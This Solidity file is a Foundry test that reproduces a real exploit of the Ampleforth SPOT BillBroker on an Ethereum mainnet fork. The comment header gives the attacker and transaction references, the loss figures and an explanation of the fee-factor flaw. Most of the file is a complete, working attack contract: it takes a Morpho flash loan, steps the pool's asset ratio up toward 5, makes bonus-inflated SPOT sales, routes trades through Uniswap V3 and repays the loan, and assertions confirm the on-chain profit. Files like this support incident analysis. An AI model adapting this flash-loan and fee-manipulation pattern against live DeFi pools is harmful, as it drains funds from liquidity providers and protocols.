// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// @KeyInfo - Total Lost : ~19.4K USD (12,537.62 USDC + 109,781.73 SPOT) over this attack and its repeats by other senders in blocks 26742695-26743005; ~1.07K USD in this transaction (-2,115.39 USDC, +16,763.62 SPOT)
// Attacker : https://etherscan.io/address/0x3d29ac612a4b7fdfd7c2b8374ab10fb08c1840c8
// Attack Contract : https://etherscan.io/address/0x2bbbccc6259eb2f450e6c73e2ee3727494eb6524
// Vulnerable Contract : https://etherscan.io/address/0xa088aef966cad7fe0b38e28c2e07590127ab4ccb (Ampleforth SPOT BillBroker, proxy)
// Vulnerable Contract Code : https://etherscan.io/address/0x9ce5056eeed22e4569a39daa670bacd277df3ef1#code
// Attack Tx : https://etherscan.io/tx/0x13358cd683fb0cbd5ce211474f91106f55439095d7395c4bf92bb3fc9e168875 (block 26742695)

// @Analysis
// BillBroker trades SPOT against USDC at its oracle price times a fee factor. The factor depends on the pool's own asset
// ratio (USDC value / SPOT value): a 5% fee between 0.75 and 1.33, and for sales of SPOT a bonus that grows to 50% at
// ratio 5. computePerpToUSDSwapFeeFactor averages that line over the RATIO range one swap crosses, not over the amount
// swapped. Near ratio 5 a small amount moves the ratio a lot, so one large sale is paid the high bonus on far more SPOT
// than was sold there.
// 1. Flash loan USDC from Morpho.
// 2. Buy SPOT from BillBroker in small steps, each priced close to its own ratio, until the ratio is just below 5.
// 3. Sell SPOT back in a single swap that takes the ratio from 5 to 0.75. SPOT missing for it is bought on Uniswap V3.
// 4. Repeat five times, buy SPOT once more at the flat 5% fee and sell it on Uniswap V3, repay the loan.
// The oracle price does not change during the attack. The target ratios of step 2 are the ones the attack contract used;
// every swap amount is computed from the pool's reserves.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IMorpho {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IUniswapV3Pool {
    function swap(address to, bool zeroForOne, int256 amount, uint160 limit, bytes calldata data) external returns (int256, int256);
}

interface IBillBroker {
    function perpPrice() external returns (uint256);
    function swapUSDForPerps(uint256 usdAmtIn, uint256 perpAmtMin) external returns (uint256);
    function swapPerpsForUSD(uint256 perpAmtIn, uint256 usdAmtMin) external returns (uint256);
}

IERC20 constant USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
IERC20 constant SPOT = IERC20(0xC1f33e0cf7e40a67375007104B929E49a581bafE);
IMorpho constant MORPHO = IMorpho(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb);
IBillBroker constant BROKER = IBillBroker(0xA088Aef966CAD7fE0B38e28c2E07590127Ab4ccB);
IUniswapV3Pool constant POOL_A = IUniswapV3Pool(0x7E0C73AF898E1ad50a8eFd7D3A678C23cD90b74C); // USDC/SPOT
IUniswapV3Pool constant POOL_B = IUniswapV3Pool(0x898aDC9aa0C23DCE3fED6456C34DbE2b57784325); // USDC/SPOT

contract BillBroker_exp is Test {
    function setUp() public {
        vm.createSelectFork("mainnet", 26_742_694);
        vm.label(address(BROKER), "BillBroker");
        vm.label(address(USDC), "USDC");
        vm.label(address(SPOT), "SPOT");
    }

    function testExploit() public {
        uint256 usdcBefore = USDC.balanceOf(address(BROKER));
        uint256 spotBefore = SPOT.balanceOf(address(BROKER));
        BillBrokerAttack attack = new BillBrokerAttack();
        attack.run();
        uint256 lost = usdcBefore - USDC.balanceOf(address(BROKER));
        uint256 gained = SPOT.balanceOf(address(BROKER)) - spotBefore;
        uint256 profit = USDC.balanceOf(address(attack));
        emit log_named_decimal_uint("BillBroker USDC lost", lost, 6);
        emit log_named_decimal_uint("BillBroker SPOT received", gained, 9);
        emit log_named_decimal_uint("Attacker USDC profit", profit, 6);
        // on chain: 2,115.393180 USDC lost, 16,763.624403064 SPOT received, 137.765305 USDC profit
        assertApproxEqAbs(lost, 2_115_393_180, 0.001e6);
        assertApproxEqAbs(gained, 16_763_624_403_064, 0.01e9);
        assertApproxEqAbs(profit, 137_765_305, 0.001e6);
    }
}

contract BillBrokerAttack {
    uint256 constant CHUNK = 10_000e9; // SPOT per Uniswap swap
    uint256 price; // USD per SPOT, 18 decimals

    function run() external {
        MORPHO.flashLoan(address(USDC), 59_716e6, "");
    }

    function onMorphoFlashLoan(uint256 assets, bytes calldata) external {
        USDC.approve(address(BROKER), type(uint256).max);
        SPOT.approve(address(BROKER), type(uint256).max);
        price = BROKER.perpPrice();

        for (uint256 cycle; cycle < 5; cycle++) {
            _buySpotInSteps();
            uint256 amount = _saleDownTo(0.7501e18);
            uint256 held = SPOT.balanceOf(address(this));
            if (amount > held) _buyOnUniswap(amount - held);
            BROKER.swapPerpsForUSD(amount, 1);
        }

        // the flat part of the fee line is cheaper than Uniswap: buy there once more and sell it on Uniswap
        _buyUpTo(0.7499e18);
        _buyUpTo(1.3299e18);
        _buyUpTo(1.3297456749e18);
        _sellOnUniswap(SPOT.balanceOf(address(this)));
        USDC.approve(address(MORPHO), assets);
    }

    function _buySpotInSteps() internal {
        uint64[23] memory ratios = [
            0.7499e18, 1.3299e18, 1.4560511902e18, 1.6050495305e18, 1.7640874193e18, 1.930017215e18,
            2.1012677183e18, 2.27688131e18, 2.4562082822e18, 2.6387767612e18, 2.8242273915e18, 3.0122767566e18,
            3.2026952251e18, 3.3952927167e18, 3.5899091228e18, 3.7864076162e18, 3.984669831e18, 4.1845922915e18,
            4.3860837277e18, 4.5890629853e18, 4.7934574123e18, 4.9992015584e18, 4.9999531803e18
        ];
        for (uint256 i; i < ratios.length; i++) _buyUpTo(ratios[i]);
    }

    /// Buys SPOT for the USDC that, at the oracle price, moves the ratio up to `ratio`.
    function _buyUpTo(uint256 ratio) internal {
        (uint256 usd, uint256 perp) = _reserves();
        uint256 target = perp * ratio / 1e18;
        if (target > usd) BROKER.swapUSDForPerps((target - usd) / (1e18 + ratio), 1);
    }

    /// SPOT that, sold at the oracle price, moves the ratio down to `ratio`.
    function _saleDownTo(uint256 ratio) internal view returns (uint256) {
        (uint256 usd, uint256 perp) = _reserves();
        return (usd - perp * ratio / 1e18) * 1e21 / (1e18 + ratio) / price;
    }

    /// Pool reserves in USD with 24 decimals.
    function _reserves() internal view returns (uint256 usd, uint256 perp) {
        usd = USDC.balanceOf(address(BROKER)) * 1e18;
        perp = SPOT.balanceOf(address(BROKER)) * price / 1e3;
    }

    /// The first chunk is cheaper in POOL_A, the rest in POOL_B.
    function _buyOnUniswap(uint256 amount) internal {
        for (bool first = amount > CHUNK; amount > 0; first = false) {
            uint256 part = amount < CHUNK ? amount : CHUNK;
            (first ? POOL_A : POOL_B).swap(address(this), true, -int256(part), 4_295_128_740, "");
            amount -= part;
        }
    }

    function _sellOnUniswap(uint256 amount) internal {
        for (bool first = true; amount > 0; first = false) {
            uint256 part = amount < CHUNK ? amount : CHUNK;
            (first ? POOL_A : POOL_B).swap(
                address(this), false, int256(part), 1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_341, ""
            );
            amount -= part;
        }
    }

    function uniswapV3SwapCallback(int256 usdcOwed, int256 spotOwed, bytes calldata) external {
        if (usdcOwed > 0) USDC.transfer(msg.sender, uint256(usdcOwed));
        if (spotOwed > 0) SPOT.transfer(msg.sender, uint256(spotOwed));
    }
}
